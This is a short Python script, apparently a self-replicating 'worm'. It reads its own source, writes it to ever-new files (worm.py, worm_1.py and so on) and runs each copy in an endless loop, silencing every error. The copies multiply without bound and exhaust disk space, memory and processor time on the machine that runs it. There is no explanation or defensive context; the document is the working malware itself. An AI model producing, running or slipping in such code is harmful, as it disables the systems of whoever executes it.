import os
import runpy

base_name = "worm"
extension = ".py"
filename = f"{base_name}{extension}"
counter = 1
with open(__file__, "r") as current_file:
    my_own_code = current_file.read()
while True:
    try:
        while os.path.exists(filename):
            filename = f"{base_name}_{counter}{extension}"
            counter += 1

        with open(filename, "w") as file:
            file.write(my_own_code)
        runpy.run_path(filename)
    except Exception:
        pass